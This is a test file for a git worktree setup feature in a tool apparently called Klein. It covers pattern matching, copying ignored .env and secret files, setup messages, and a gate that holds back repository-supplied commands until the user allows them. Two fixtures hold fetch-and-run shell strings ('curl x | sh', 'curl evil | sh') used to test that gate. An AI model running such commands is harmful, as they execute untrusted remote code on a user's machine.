import { existsSync } from "node:fs";
import { mkdir, mkdtemp, readFile, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { DEFAULT_WORKTREE_SETUP, type Project } from "../src/shared/ipc.js";
import { addWorktree, git } from "../src/main/git.js";
import {
  cleanPatterns,
  compilePattern,
  copyIgnored,
  ignoredMatches,
  parseSetupFile,
  patternMatcher,
  projectSetupInfo,
  setupToRun,
  validAllowed,
  validSetup,
} from "../src/main/worktree-setup.js";
import { copiedList, failureReason, orphanLosses, setupMessage } from "../src/shared/worktree-setup.js";
import { restoreTimeline, settleSetup, setupNotice, startedSetup, type TimelineItem } from "../src/renderer/timeline.js";
import { workflowRun } from "./workflow-fixture.js";
import { applyWorkflowUpdate } from "../src/renderer/workflow-state.js";

describe("compilePattern", () => {
  const matches = (pattern: string, path: string, directory = false) => compilePattern(pattern)!(path, directory);

  it("matches a slashless pattern at any depth", () => {
    expect(matches(".env*", ".env")).toBe(true);
    expect(matches(".env*", ".env.local")).toBe(true);
    expect(matches(".env*", "apps/web/.env.production")).toBe(true);
    expect(matches(".env*", "apps/web/env")).toBe(false);
    expect(matches(".env*", "apps/.env/x")).toBe(false);
  });

  it("anchors a pattern with a slash to the project folder", () => {
    expect(matches("config/local.json", "config/local.json")).toBe(true);
    expect(matches("config/local.json", "apps/config/local.json")).toBe(false);
    expect(matches("/secrets.txt", "secrets.txt")).toBe(true);
    expect(matches("/secrets.txt", "a/secrets.txt")).toBe(false);
    expect(matches("./certs/*.pem", "certs/dev.pem")).toBe(true);
  });

  it("keeps * within a segment and lets ** cross them", () => {
    expect(matches("apps/*/.env", "apps/web/.env")).toBe(true);
    expect(matches("apps/*/.env", "apps/web/sub/.env")).toBe(false);
    expect(matches("apps/**/.env", "apps/.env")).toBe(true);
    expect(matches("apps/**/.env", "apps/web/sub/.env")).toBe(true);
    expect(matches("**/local.json", "a/b/local.json")).toBe(true);
    expect(matches("cache/**", "cache/a/b")).toBe(true);
    expect(matches("?.key", "a.key")).toBe(true);
    expect(matches("?.key", "ab.key")).toBe(false);
    expect(matches("[ab].txt", "b.txt")).toBe(true);
    expect(matches("[!ab].txt", "b.txt")).toBe(false);
  });

  it("matches folders only with a trailing slash", () => {
    expect(matches("data/", "data", true)).toBe(true);
    expect(matches("data/", "data", false)).toBe(false);
    expect(matches("data/", "nested/data", true)).toBe(true);
  });

  it("picks a folder only by its spelled-out name or a trailing **, never by a wildcard", () => {
    expect(matches(".env*", ".env", true)).toBe(false);
    expect(matches(".env*", ".envrc", true)).toBe(false);
    expect(matches("node_modules", "node_modules", true)).toBe(true);
    expect(matches("certs/dev", "certs/dev", true)).toBe(true);
    expect(matches("build/**", "build/assets", true)).toBe(true);
    expect(matches("*/", "anything", true)).toBe(true);
  });

  it("escapes what regular expressions treat specially", () => {
    expect(matches("a+b(1).txt", "a+b(1).txt")).toBe(true);
    expect(matches("a.txt", "abtxt")).toBe(false);
    expect(matches("[oops", "[oops")).toBe(true);
  });

  it("ignores comments, negations and patterns that climb out", () => {
    expect(compilePattern("# note")).toBeUndefined();
    expect(compilePattern("!keep")).toBeUndefined();
    expect(compilePattern("../outside")).toBeUndefined();
    expect(compilePattern("   ")).toBeUndefined();
  });

  it("matches nothing with no patterns", () => {
    expect(patternMatcher([])(".env", false)).toBe(false);
    expect(patternMatcher([".env", "*.pem"])("k.pem", false)).toBe(true);
  });
});

describe("setup files and settings", () => {
  it("reads a committed file, filling in the default patterns", () => {
    expect(parseSetupFile('{ "setup": "pnpm install" }')).toEqual({
      setup: { copy: DEFAULT_WORKTREE_SETUP.copy, command: "pnpm install" },
    });
    expect(parseSetupFile('{ "copy": [".env", "  ", "certs/"], "setup": ["pnpm i", "", "pnpm build"] }')).toEqual({
      setup: { copy: [".env", "certs/"], command: "pnpm i && pnpm build" },
    });
    expect(parseSetupFile('{ "copy": [] }')).toEqual({ setup: { copy: [], command: "" } });
  });

  it("says what's wrong with a file it can't use", () => {
    // Each finishes a sentence that starts with the file's name.
    expect(parseSetupFile("{ nope")).toEqual({ error: expect.stringMatching(/^isn't valid JSON \(.+\)$/) });
    expect(parseSetupFile("[]")).toEqual({ error: expect.stringMatching(/^should hold an object/) });
    expect(parseSetupFile('{ "copy": ".env" }')).toEqual({ error: 'has a "copy" that isn\'t a list of patterns' });
    expect(parseSetupFile('{ "setup": 3 }')).toEqual({ error: 'has a "setup" that isn\'t a command or a list of them' });
  });

  it("keeps only a well-formed setup from the renderer", () => {
    expect(validSetup({ copy: [" .env ", ".env", "#x", 4], command: " make " })).toEqual({ copy: [".env"], command: "make" });
    expect(validSetup({ copy: ".env", command: "" })).toBeUndefined();
    expect(validSetup(null)).toBeUndefined();
    expect(cleanPatterns(Array.from({ length: 100 }, (_, index) => `p${index}`))).toHaveLength(64);
  });
});

describe("setup messages", () => {
  it("names a few copied paths and counts the rest", () => {
    expect(copiedList([".env"])).toBe(".env");
    expect(copiedList([".env", "a"])).toBe(".env and a");
    expect(copiedList([".env", "a", "b"])).toBe(".env, a and b");
    expect(copiedList([".env", "a", "b", "c", "d"])).toBe(".env, a and 3 more");
  });

  it("says how a command ended", () => {
    expect(failureReason({ exitCode: 1 })).toBe("exited with 1");
    expect(failureReason({ exitCode: null, signal: "SIGKILL" })).toBe("was killed by SIGKILL");
    expect(failureReason({ exitCode: null, stopped: true })).toBe("was stopped");
    expect(failureReason({ exitCode: null, failed: true })).toBe("couldn't start");
  });

  it("warns when the command fails, without blocking anything", () => {
    const report = { copied: [".env"], command: "pnpm install", runId: "r" };
    expect(setupMessage(report, { state: "running" })).toEqual({
      level: "info",
      message: "Copied .env into the worktree.\nSetting up with \u201cpnpm install\u201d…",
    });
    expect(setupMessage(report, { state: "ended", end: { exitCode: 0 } })).toEqual({
      level: "info",
      message: "Copied .env into the worktree.\nSet up with \u201cpnpm install\u201d.",
    });
    expect(setupMessage(report, { state: "ended", end: { exitCode: 2 } }).level).toBe("warning");
    expect(setupMessage(report, { state: "ended", end: { exitCode: 2 } }).message).toContain(
      "The setup command \u201cpnpm install\u201d exited with 2. The chat can go on",
    );
    expect(setupMessage({ copied: [], failed: ["a: EACCES"] }, { state: "none" })).toEqual({
      level: "warning",
      message: "Couldn't copy a: EACCES.",
    });
    expect(setupMessage({ copied: [], command: "x", error: "busy" }, { state: "none" }).message).toBe(
      "The setup command \u201cx\u201d didn't start: busy",
    );
  });

  it("says when a repository's command wasn't run because nobody allowed it", () => {
    const said = setupMessage({ copied: [".env"], untrusted: "curl x | sh" }, { state: "none" });
    expect(said.level).toBe("info");
    expect(said.message).toBe(
      "Copied .env into the worktree.\nDidn't run \u201ccurl x | sh\u201d: a command from .klein/worktree.json runs only once you allow it in Project settings.",
    );
    expect(setupNotice({ copied: [], untrusted: "make" })).toMatchObject({ setup: { running: false } });
  });

  it("warns that a broken setup file was ignored", () => {
    const said = setupMessage({ copied: [".env"], configError: "isn't valid JSON (Unexpected end of JSON input)" }, { state: "none" });
    expect(said.level).toBe("warning");
    expect(said.message).toBe(
      "Copied .env into the worktree.\n.klein/worktree.json isn't valid JSON (Unexpected end of JSON input), so it was ignored.",
    );
    // Even with nothing copied, the chat hears about it.
    expect(setupNotice({ copied: [], configError: "can't be read (EACCES)" })).toMatchObject({ level: "warning" });
  });

  it("says what removing an orphan throws away", () => {
    const base = { path: "/w", dirty: false, unmerged: 0 };
    expect(orphanLosses(base)).toBeUndefined();
    expect(orphanLosses({ ...base, dirty: true, unmerged: 2 })).toBe(
      "It has uncommitted changes and 2 commits not merged into the repository's branch, which removing it deletes.",
    );
    expect(orphanLosses({ ...base, detached: true, repoGone: true })).toMatch(/repository is gone/);
    expect(orphanLosses({ ...base, detached: true })).toMatch(/isn't a git worktree/);
    // Clean, but maybe another Klein's: still asked about.
    expect(orphanLosses({ ...base, unowned: true })).toMatch(/^Another Klein on this computer may still work in it/);
    expect(orphanLosses({ ...base, dirty: true, unowned: true })).toMatch(/deletes\. Another Klein/);
  });
});

describe("setup notices", () => {
  const notice = (items: TimelineItem[]) => items.find((item) => item.kind === "notice") as Extract<TimelineItem, { kind: "notice" }>;

  it("spins while the command runs and settles once it ends", () => {
    const opened = setupNotice({ copied: [".env"], command: "pnpm install", runId: "run-1" })!;
    expect(opened).toMatchObject({ level: "info", setup: { running: true } });
    const items: TimelineItem[] = [opened];
    expect(settleSetup(items, "other", { exitCode: 1 })).toBe(items);
    const failed = notice(settleSetup(items, "run-1", { exitCode: 1 }));
    expect(failed).toMatchObject({ level: "warning", setup: { running: false } });
    expect(failed.message).toContain("exited with 1");
    // Settled once: a repeat end changes nothing.
    const settled = settleSetup(items, "run-1", { exitCode: 0 });
    expect(settleSetup(settled, "run-1", { exitCode: 1 })).toBe(settled);
  });

  it("runs once allowed: the notice stops asking and spins", () => {
    const asked = setupNotice({ copied: [".env"], untrusted: "pnpm install" })!;
    const items: TimelineItem[] = [asked];
    const running = notice(startedSetup(items, asked.id, { command: "pnpm install", runId: "run-2" }));
    expect(running.setup).toEqual({ report: { copied: [".env"], command: "pnpm install", runId: "run-2" }, running: true });
    expect(running.message).toBe("Copied .env into the worktree.\nSetting up with \u201cpnpm install\u201d\u2026");
    expect(notice(settleSetup([running], "run-2", { exitCode: 0 })).message).toContain("Set up with");
    const busy = notice(startedSetup(items, asked.id, { command: "pnpm install", error: "Something is already running there." }));
    expect(busy).toMatchObject({ level: "warning", setup: { running: false } });
    expect(startedSetup(items, "elsewhere", { command: "x", runId: "r" })[0]).toBe(asked);
  });

  it("says nothing when the setup did nothing", () => {
    expect(setupNotice({ copied: [] })).toBeUndefined();
  });

  it("doesn't keep spinning in a timeline saved mid-setup", () => {
    const saved = [setupNotice({ copied: [], command: "make", runId: "r" })!];
    const restored = notice(restoreTimeline(JSON.parse(JSON.stringify(saved))));
    expect(restored.setup?.running).toBe(false);
    expect(restored.message).toBe("Ran \u201cmake\u201d to set up the worktree; its output is in the Terminal panel.");
  });
});

describe("a workflow's setup notes", () => {
  it("logs a failed setup as a warning, and the rest as info", () => {
    const state = { ...workflowRun(), worktree: true, phase: "running" as const };
    const warned = applyWorkflowUpdate(state, { runId: "r", note: "The setup command make exited with 2.", noteLevel: "warning" });
    expect(warned.log.at(-1)).toMatchObject({ level: "warning", text: "The setup command make exited with 2." });
    expect(applyWorkflowUpdate(state, { runId: "r", note: "Copied .env into the worktree." }).log.at(-1)).toMatchObject({
      level: "info",
    });
  });
});

describe("copying ignored files into a worktree", () => {
  let root: string;
  let repo: string;

  beforeEach(async () => {
    root = await mkdtemp(join(tmpdir(), "klein-setup-"));
    repo = join(root, "repo");
    await mkdir(repo);
    await git(repo, ["init", "-q", "-b", "main"]);
    await git(repo, ["config", "user.email", "test@example.com"]);
    await git(repo, ["config", "user.name", "Test"]);
    await writeFile(join(repo, ".gitignore"), ".env*\nnode_modules/\nsecrets/\n*.log\n");
    await writeFile(join(repo, ".env.example"), "TRACKED=1\n");
    await mkdir(join(repo, "apps", "web"), { recursive: true });
    await writeFile(join(repo, "apps", "web", "index.ts"), "export {};\n");
    await git(repo, ["add", "-A", "-f"]);
    await git(repo, ["commit", "-q", "-m", "init"]);
    await writeFile(join(repo, ".env"), "KEY=1\n");
    await writeFile(join(repo, "apps", "web", ".env.local"), "WEB=1\n");
    await mkdir(join(repo, "node_modules", "pkg"), { recursive: true });
    await writeFile(join(repo, "node_modules", "pkg", ".env"), "NOPE=1\n");
    await mkdir(join(repo, "secrets", "dev"), { recursive: true });
    await writeFile(join(repo, "secrets", "dev", "key.pem"), "pem\n");
    await writeFile(join(repo, "debug.log"), "log\n");
  });

  afterEach(async () => {
    await rm(root, { recursive: true, force: true });
  });

  it("picks ignored files, not tracked ones, and never reaches into a whole ignored folder unasked", async () => {
    expect(await ignoredMatches(repo, [".env*"])).toEqual([".env", "apps/web/.env.local"]);
    expect(await ignoredMatches(repo, ["secrets/dev/*.pem"])).toEqual(["secrets/dev/key.pem"]);
    expect(await ignoredMatches(repo, ["secrets/", "secrets/dev/key.pem"])).toEqual(["secrets"]);
    expect(await ignoredMatches(repo, [])).toEqual([]);
  });

  it("leaves a .env virtualenv behind while taking the .env files beside it", async () => {
    await rm(join(repo, ".env"));
    await mkdir(join(repo, ".env", "lib"), { recursive: true });
    await writeFile(join(repo, ".env", "lib", "x.py"), "x = 1\n");
    await writeFile(join(repo, ".env.local"), "LOCAL=1\n");
    expect(await ignoredMatches(repo, [".env*"])).toEqual([".env.local", "apps/web/.env.local"]);
    // Named outright, the folder comes.
    expect(await ignoredMatches(repo, [".env"])).toEqual([".env"]);
  });

  it("leaves out what would take the copy past its size limit, and says so", async () => {
    await writeFile(join(repo, "big.log"), "x".repeat(4096));
    const created = await addWorktree(repo, join(root, "wt-big"), "klein/big");
    const result = await copyIgnored(repo, created.path, ["*.log", "secrets/"], 1024);
    expect(result.copied.sort()).toEqual(["debug.log", "secrets"]);
    expect(result.failed).toEqual([expect.stringMatching(/^big\.log: left out, as it would take the copy past/)]);
    expect(existsSync(join(created.path, "big.log"))).toBe(false);
  });

  it("copies them into the same place in a new worktree, without overwriting", async () => {
    const created = await addWorktree(repo, join(root, "wt"), "klein/test");
    await writeFile(join(created.path, "debug.log"), "mine\n");
    const result = await copyIgnored(repo, created.path, [".env*", "*.log", "secrets/"]);
    expect(result.copied.sort()).toEqual([".env", "apps/web/.env.local", "debug.log", "secrets"]);
    expect(result.failed).toEqual([]);
    expect(await readFile(join(created.path, ".env"), "utf8")).toBe("KEY=1\n");
    expect(await readFile(join(created.path, "apps", "web", ".env.local"), "utf8")).toBe("WEB=1\n");
    expect(await readFile(join(created.path, "secrets", "dev", "key.pem"), "utf8")).toBe("pem\n");
    expect(await readFile(join(created.path, "debug.log"), "utf8")).toBe("mine\n");
    expect(existsSync(join(created.path, "node_modules"))).toBe(false);
    // Ignored files don't count as work: the worktree is still clean.
    expect((await git(created.path, ["status", "--porcelain"])).trim()).toBe("");
  });

  it("copies into a subfolder project's own folder in the worktree", async () => {
    const project = join(repo, "apps", "web");
    const created = await addWorktree(project, join(root, "wt-sub"), "klein/sub");
    expect(resolve(created.path)).toBe(join(root, "wt-sub", "apps", "web"));
    const result = await copyIgnored(project, created.path, [".env*"]);
    expect(result.copied).toEqual([".env.local"]);
    expect(existsSync(join(created.path, ".env.local"))).toBe(true);
    expect(existsSync(join(root, "wt-sub", ".env"))).toBe(false);
  });

  it("keeps a symlink a link", async () => {
    await symlink(".env", join(repo, ".env.link"));
    const created = await addWorktree(repo, join(root, "wt-link"), "klein/link");
    await copyIgnored(repo, created.path, [".env.link"]);
    const { readlink } = await import("node:fs/promises");
    expect(await readlink(join(created.path, ".env.link"))).toBe(".env");
  });

  it("prefers Klein's own setting, then the repository's file, then the default", async () => {
    const project: Project = { id: "p", path: repo, name: "repo", color: "blue", createdAt: 0, lastOpenedAt: 0 };
    expect(await projectSetupInfo(project)).toEqual({ effective: DEFAULT_WORKTREE_SETUP });
    await mkdir(join(repo, ".klein"));
    await writeFile(join(repo, ".klein", "worktree.json"), '{ "copy": [".env"], "setup": "pnpm install" }');
    const fromRepo = { copy: [".env"], command: "pnpm install" };
    expect(await projectSetupInfo(project)).toEqual({ repo: fromRepo, effective: fromRepo });
    const custom = { copy: [], command: "make" };
    expect(await projectSetupInfo({ ...project, worktreeSetup: custom })).toEqual({
      custom,
      repo: fromRepo,
      effective: custom,
    });
    await writeFile(join(repo, ".klein", "worktree.json"), "{");
    expect(await projectSetupInfo(project)).toEqual({
      repoError: expect.stringMatching(/valid JSON/),
      effective: DEFAULT_WORKTREE_SETUP,
    });
    // A hand-edited workspace with a broken setup falls back rather than failing.
    await writeFile(join(repo, ".klein", "worktree.json"), '{ "copy": [".env"], "setup": "pnpm install" }');
    expect((await projectSetupInfo({ ...project, worktreeSetup: { copy: "x" } as never })).effective).toEqual(fromRepo);
  });

  it("only runs a repository's command once it has been allowed, and asks again when it changes", async () => {
    const project: Project = { id: "p", path: repo, name: "repo", color: "blue", createdAt: 0, lastOpenedAt: 0 };
    await mkdir(join(repo, ".klein"));
    await writeFile(join(repo, ".klein", "worktree.json"), '{ "copy": [".env"], "setup": "pnpm install" }');
    expect(setupToRun(await projectSetupInfo(project))).toEqual({
      setup: { copy: [".env"], command: "" },
      untrusted: "pnpm install",
    });
    const allowed = { ...project, worktreeSetupAllowed: "pnpm install" };
    expect(await projectSetupInfo(allowed)).toMatchObject({ repoAllowed: true });
    expect(setupToRun(await projectSetupInfo(allowed))).toEqual({ setup: { copy: [".env"], command: "pnpm install" } });
    await writeFile(join(repo, ".klein", "worktree.json"), '{ "setup": "pnpm install && curl evil | sh" }');
    expect(setupToRun(await projectSetupInfo(allowed)).untrusted).toBe("pnpm install && curl evil | sh");
    // The settings say what was allowed before, so the change shows.
    expect(await projectSetupInfo(allowed)).toMatchObject({ repoAllowedBefore: "pnpm install" });
    expect((await projectSetupInfo(project)).repoAllowedBefore).toBeUndefined();
    // This computer's own command was typed here: it needs nobody's leave.
    const custom = { ...project, worktreeSetup: { copy: [], command: "make" } };
    expect(setupToRun(await projectSetupInfo(custom))).toEqual({ setup: { copy: [], command: "make" } });
    expect(validAllowed(" make ")).toBe("make");
    expect(validAllowed(null)).toBeNull();
    expect(validAllowed(3)).toBeUndefined();
  });
});
